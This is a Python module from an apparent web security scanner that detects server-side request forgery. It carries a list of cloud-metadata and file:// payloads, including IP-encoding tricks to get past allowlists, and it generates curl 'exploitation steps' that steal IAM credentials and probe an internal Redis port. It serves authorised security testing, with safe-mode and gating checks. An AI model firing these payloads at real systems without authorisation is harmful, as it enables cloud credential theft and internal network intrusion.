"""
ssrf_detect — in-band detection of Server-Side Request Forgery in parameters/form fields.

It injects internal and cloud-metadata URLs and flags responses that come back containing
content only the SERVER could have fetched: AWS/GCP metadata, or /etc/passwd via file://.
URL-shaped parameters (url, uri, src, dest, callback, webhook, proxy, fetch, image, …) are
prioritised. Confirmation requires a concrete content signal — no guessing — so this is
MEDIUM with medium confidence; blind SSRF needs an out-of-band check (future).

Skipped in safe mode.
"""
from __future__ import annotations

import re
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import unquote

from loguru import logger

from scanner.engine import Finding, Severity, ScanEngine
from scanner.oob.oob_confirm import OOBConfirmer, oob_confirmation_enabled
from scanner.severity import sort_by_severity
from scanner.vulns._common import Injector, evidence, is_safe_mode, iter_injectors

MODULE = "ssrf_detect"

# Cap the OOB injection surface so an authorised confirmation run stays bounded.
_OOB_MAX = 20

_URL_HINTS = ("url", "uri", "link", "src", "source", "dest", "redirect", "callback",
              "webhook", "proxy", "fetch", "load", "image", "img", "file", "path",
              "domain", "host", "site", "page", "feed", "data", "target", "next")

# (payload, signature regex, what it proves)
# Signatures must match content ONLY a real metadata/file response contains — never a
# substring of the payload itself (e.g. "meta-data", "computeMetadata"), or a reflected
# payload would false-positive. The injected payload is stripped from the body before
# matching as a second safeguard (see _test).
# AWS IMDS content signature — reused for every alternative IP encoding of 169.254.169.254.
_AWS_META_RE = re.compile(
    r"ami-id|instance-id|iam/security-credentials|public-keys/|local-ipv4|reservation-id", re.I)

_PAYLOADS: list[tuple[str, "re.Pattern[str]", str]] = [
    ("http://169.254.169.254/latest/meta-data/",
     _AWS_META_RE,
     "AWS instance metadata"),
    ("http://metadata.google.internal/computeMetadata/v1/",
     re.compile(r"service-accounts/|numeric-project-id|attributes/|hostname\b", re.I),
     "GCP instance metadata"),
    # Other cloud providers (same link-local idea, provider-specific paths/signatures).
    ("http://169.254.169.254/metadata/v1.json",
     re.compile(r"\bdroplet_id\b|\"floating_ip\"|\"interfaces\".*\"public\"", re.I),
     "DigitalOcean droplet metadata"),
    ("http://169.254.169.254/opc/v1/instance/",
     re.compile(r"availabilityDomain|compartmentId|ociAdId|canonicalRegionName", re.I),
     "Oracle OCI instance metadata"),
    ("http://100.100.100.200/latest/meta-data/",
     re.compile(r"image-id|region-id|zone-id|instance/instance-type", re.I),
     "Alibaba Cloud metadata"),
    ("http://169.254.169.254/metadata/instance?api-version=2021-02-01",
     re.compile(r"azEnvironment|\bvmId\b|subscriptionId|\"compute\"\s*:", re.I),
     "Azure instance metadata"),
    # Link-local bypass encodings — defeat allowlists that only block the literal dotted quad.
    # All of these resolve to 169.254.169.254 and hit the same AWS IMDS content.
    ("http://2852039166/latest/meta-data/", _AWS_META_RE, "AWS metadata (decimal-IP bypass)"),
    ("http://0xA9FEA9FE/latest/meta-data/", _AWS_META_RE, "AWS metadata (hex-IP bypass)"),
    ("http://0251.0376.0251.0376/latest/meta-data/", _AWS_META_RE, "AWS metadata (octal-IP bypass)"),
    ("http://[::ffff:169.254.169.254]/latest/meta-data/", _AWS_META_RE,
     "AWS metadata (IPv6-mapped bypass)"),
    ("file:///etc/passwd",
     re.compile(r"root:.*?:0:0:", re.I),
     "/etc/passwd via file://"),
]


def _is_url_param(name: str) -> bool:
    n = name.lower()
    return any(h in n for h in _URL_HINTS)


def _exploitation_steps(inj: Injector, payload: str) -> list[dict]:
    """Weaponise a confirmed SSRF: re-fetch the target, steal cloud creds, pivot internally."""
    if inj.proof is None:
        return [{"step": 1, "description": "Re-issue the confirmed SSRF payload in this form field.",
                 "command": f"<inject into {inj.label}>: {payload}"}]
    creds = "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
    return [
        {"step": 1, "description": "Re-trigger the SSRF to fetch the confirmed internal/metadata URL.",
         "command": f'curl -sk "{inj.proof(payload)}"'},
        {"step": 2, "description": "Steal cloud IAM credentials from the metadata endpoint.",
         "command": f'curl -sk "{inj.proof(creds)}"'},
        {"step": 3, "description": "Pivot: probe internal services/ports through the parameter.",
         "command": f'curl -sk "{inj.proof("http://127.0.0.1:6379/")}"'},
    ]


def _finding(inj: Injector, payload: str, signal: str,
             proof_lines: list[str] | None = None) -> Finding:
    proof_url = inj.proof(payload) if inj.proof else None
    return Finding(
        module=MODULE,
        title=f"Server-Side Request Forgery: {inj.param}",
        description=(f"Parameter '{inj.param}' causes the server to fetch an attacker-supplied URL and "
                     f"return the result: the payload {payload!r} brought back {signal} — content only "
                     "the server could reach. Impact: an attacker can read cloud instance metadata "
                     "(stealing IAM credentials), reach internal-only services and admin panels, scan "
                     "the internal network, or read local files via file://. Reported MEDIUM because the "
                     "fetch is confirmed in-band; impact depends on what the server can reach — an "
                     "out-of-band test raises this to proven blind SSRF."),
        severity=Severity.MEDIUM,
        recommendation=("Allowlist outbound destinations by exact host, and resolve the hostname then "
                        "re-check the resolved IP against a blocklist of link-local (169.254.0.0/16), "
                        "loopback and RFC-1918 ranges to defeat DNS-rebinding; re-validate after every "
                        "redirect (do not follow redirects to internal IPs). Permit only http/https, "
                        "fetch through a dedicated egress proxy with no cloud-metadata access, and "
                        "disable unused URL fetchers. Confirm exploitability with an out-of-band (OOB) "
                        "interaction test."),
        raw={"location": inj.label, "parameter": inj.param, "payload": payload,
             "signal": signal, "proof_url": proof_url, "confidence": "medium",
             "verified": True,
             "verification": f"server-fetched content returned in the response ({signal})",
             "evidence": proof_lines or [f"injected into {inj.label}: {payload}"],
             "exploitation": _exploitation_steps(inj, payload)},
    )


def _strip_reflection(text: str, payload: str) -> str:
    """Remove the injected payload (URL-decoded) from the response so a mere reflection
    of our own URL can't be mistaken for a fetched metadata/file response."""
    decoded = unquote(text)
    return decoded.replace(payload, "").replace(unquote(payload), "")


def _baseline_signals(inj: Injector) -> set[str]:
    """Signatures already present for a benign URL value — such a response carries the content
    independently of our SSRF payload (a monitoring/status page that lists cloud metadata, a text
    endpoint quoting /etc/passwd), so those signatures cannot be trusted for this input."""
    base = inj.inject("http://hades-ssrf-benign.invalid/")
    if base is None:
        return set()
    body = _strip_reflection(base.text, "http://hades-ssrf-benign.invalid/")
    low = body.lower()
    if "<html" in low or "<!doctype" in low:
        return set()
    return {signal for _p, sig_re, signal in _PAYLOADS if sig_re.search(body)}


def _test(inj: Injector) -> Finding | None:
    pre_present = _baseline_signals(inj)
    for payload, sig_re, signal in _PAYLOADS:
        if signal in pre_present:
            continue  # signature already present for a benign value → untrustworthy
        resp = inj.inject(payload)
        if resp is None:
            continue
        body = _strip_reflection(resp.text, payload)
        # An HTML document is the app reflecting our input, not a metadata/file body.
        low = body.lower()
        if "<html" in low or "<!doctype" in low:
            continue
        if sig_re.search(body):
            return _finding(inj, payload, signal,
                            evidence(inj, payload, resp,
                                     indicator=f"server-fetched content present (absent in baseline): "
                                               f"{signal}"))
    return None


def _oob_blind_finding(inj: Injector, hit, url: str) -> Finding:
    """A fresh HIGH, OOB-verified finding for a blind SSRF (no in-band reflection)."""
    return Finding(
        module=MODULE,
        title=f"Server-Side Request Forgery (out-of-band): {inj.param}",
        description=(f"Parameter '{inj.param}' caused the server to make an outbound request to a "
                     f"unique Hades callback URL: a real HTTP {hit.method} from {hit.source_ip} was "
                     "recorded, proving the server fetches attacker-supplied URLs even though nothing "
                     "is reflected in the HTTP response (blind SSRF). Impact: an attacker can read "
                     "cloud instance metadata (stealing IAM credentials), reach internal-only services "
                     "and admin panels, scan the internal network, or read local files. Proven "
                     "out-of-band, so this is HIGH with high confidence."),
        severity=Severity.HIGH,
        recommendation=("Allowlist outbound destinations by exact host, and resolve the hostname then "
                        "re-check the resolved IP against a blocklist of link-local (169.254.0.0/16), "
                        "loopback and RFC-1918 ranges to defeat DNS-rebinding; re-validate after every "
                        "redirect. Permit only http/https, fetch through a dedicated egress proxy with "
                        "no cloud-metadata access, and disable unused URL fetchers."),
        raw={"location": inj.label, "parameter": inj.param, "payload": url,
             "proof_url": inj.proof(url) if inj.proof else url, "confidence": "high",
             "verified": True, "oob_confirmed": True, "source_ip": hit.source_ip,
             "verification": f"out-of-band callback received from {hit.source_ip} ({hit.method})",
             "evidence": [f"injected OOB callback URL into {inj.label}: {url}",
                          f"server called back from {hit.source_ip} via {hit.method}"],
             "exploitation": _exploitation_steps(inj, url)},
    )


def _upgrade_with_oob(finding: Finding, hit, url: str) -> None:
    """Promote an in-band SSRF finding (MEDIUM) to HIGH, now backed by an out-of-band callback."""
    finding.severity = Severity.HIGH
    finding.verified = True
    finding.verification = (f"out-of-band callback from {hit.source_ip} ({hit.method}) — "
                            "the server really fetches attacker-supplied URLs")
    finding.raw["verified"] = True
    finding.raw["verification"] = finding.verification
    finding.raw["oob_confirmed"] = True
    finding.raw["source_ip"] = hit.source_ip
    finding.raw["oob_proof_url"] = url
    finding.raw.setdefault("evidence", []).append(
        f"out-of-band: server called back from {hit.source_ip} ({hit.method}) on {url}")


def _confirm_oob(engine: ScanEngine, injectors: list[Injector],
                 findings: list[Finding]) -> list[Finding]:
    """Gated (--exploit + --oob-host) out-of-band pass: inject a unique callback URL into every input,
    wait once, and mark as proven any input the server actually fetched. Upgrades a matching in-band
    finding or adds a blind-SSRF one. A no-op when the gate is not met."""
    if not oob_confirmation_enabled(engine):
        return findings

    by_label = {f.raw.get("location"): f for f in findings}
    with OOBConfirmer(engine) as oob:
        if not oob.enabled:
            return findings
        pending: list[tuple[str, str, Injector]] = []
        for inj in injectors[:_OOB_MAX]:
            token, url = oob.mint()
            try:
                inj.inject(url)                       # SSRF payload: the bare callback URL
            except Exception as exc:                  # noqa: BLE001
                logger.debug(f"ssrf_detect: OOB inject into {inj.label} failed: {exc}")
            pending.append((token, url, inj))

        oob.wait()

        confirmed = 0
        for token, url, inj in pending:
            hit = oob.hit(token)
            if hit is None:
                continue
            confirmed += 1
            existing = by_label.get(inj.label)
            if existing is not None:
                _upgrade_with_oob(existing, hit, url)
            else:
                new = _oob_blind_finding(inj, hit, url)
                findings.append(new)
                by_label[inj.label] = new
    if confirmed:
        logger.info(f"ssrf_detect: {confirmed} SSRF finding(s) proven out-of-band")
    return findings


def run(engine: ScanEngine) -> list[Finding]:
    if is_safe_mode(engine):
        return [Finding(MODULE, "SSRF Scan Skipped (Safe Mode)",
                        "Active SSRF probing was skipped because safe mode is enabled.",
                        Severity.INFO, "Re-run without safe mode on an authorised target.",
                        {"reason": "safe_mode", "confidence": "high"})]

    injectors = iter_injectors(engine)
    if not injectors:
        return [Finding(MODULE, "SSRF: No Injectable Inputs Found",
                        "No URL parameters or form fields were discovered to test.",
                        Severity.INFO, "", {"confidence": "high"})]

    # Prioritise URL-shaped parameters first (more likely to fetch), but test all.
    injectors.sort(key=lambda i: 0 if _is_url_param(i.param) else 1)

    findings: list[Finding] = []
    with ThreadPoolExecutor(max_workers=engine.threads) as pool:
        for result in pool.map(_test, injectors):
            if result:
                findings.append(result)

    # Optional out-of-band confirmation (authorised, gated): upgrade to proof / catch blind SSRF.
    findings = _confirm_oob(engine, injectors, findings)

    if not findings:
        return [Finding(MODULE, "SSRF: None Detected (in-band)",
                        f"Tested {len(injectors)} input(s) with metadata/file payloads. Blind SSRF "
                        "requires an out-of-band test.",
                        Severity.INFO, "", {"inputs_tested": len(injectors), "confidence": "high"})]
    return sort_by_severity(findings)
